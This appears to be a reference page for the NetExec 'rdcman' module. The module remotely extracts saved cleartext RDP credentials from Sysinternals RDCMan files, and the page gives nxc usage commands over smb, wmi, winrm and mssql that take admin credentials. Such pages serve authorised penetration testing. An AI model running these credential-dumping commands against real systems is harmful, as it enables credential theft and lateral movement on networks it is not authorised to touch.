# `rdcman`

> Remotely dump Remote Desktop Connection Manager (sysinternals) credentials

<p class="nxc-badges"><span class="nxc-badge nb-admin">Admin</span> <span class="nxc-badge nb-ph-credential-access">Cred access</span> <span class="nxc-badge nb-cat">Credential Dumping</span> <span class="nxc-badge nb-proto">smb</span> <span class="nxc-badge nb-proto">wmi</span> <span class="nxc-badge nb-proto">winrm</span> <span class="nxc-badge nb-proto">mssql</span></p>

| | |
|---|---|
| **Access tier** | You have admin-level access |
| **Phase** | :material-key-variant: Credential access / looting |
| **Protocols** | `smb`, `wmi`, `winrm`, `mssql` |
| **Requires** | `admin-cred` |
| **Produces** | <span class="nxc-badge nb-prod-hot">cleartext creds</span> |

!!! tip "When to use it"

    Extracts Sysinternals RDCMan saved RDP credentials.

!!! note "Opsec / footprint"

    Reads RDCMan .rdg files from user profiles.

## Usage

=== "smb"

    ```bash
    nxc smb <target> -u <user> -p <pass> -M rdcman
    ```

=== "wmi"

    ```bash
    nxc wmi <target> -u <user> -p <pass> -M rdcman
    ```

=== "winrm"

    ```bash
    nxc winrm <target> -u <user> -p <pass> -M rdcman
    ```

=== "mssql"

    ```bash
    nxc mssql <target> -u <user> -p <pass> -M rdcman
    ```

## See also

[`smb` protocol](../protocols/smb.md) · [`wmi` protocol](../protocols/wmi.md) · [`winrm` protocol](../protocols/winrm.md) · [`mssql` protocol](../protocols/mssql.md) · [Methodology / kill-chain](../methodology/index.md)

---

<small>Source: `nxc/modules/rdcman.py` (44 lines)</small>
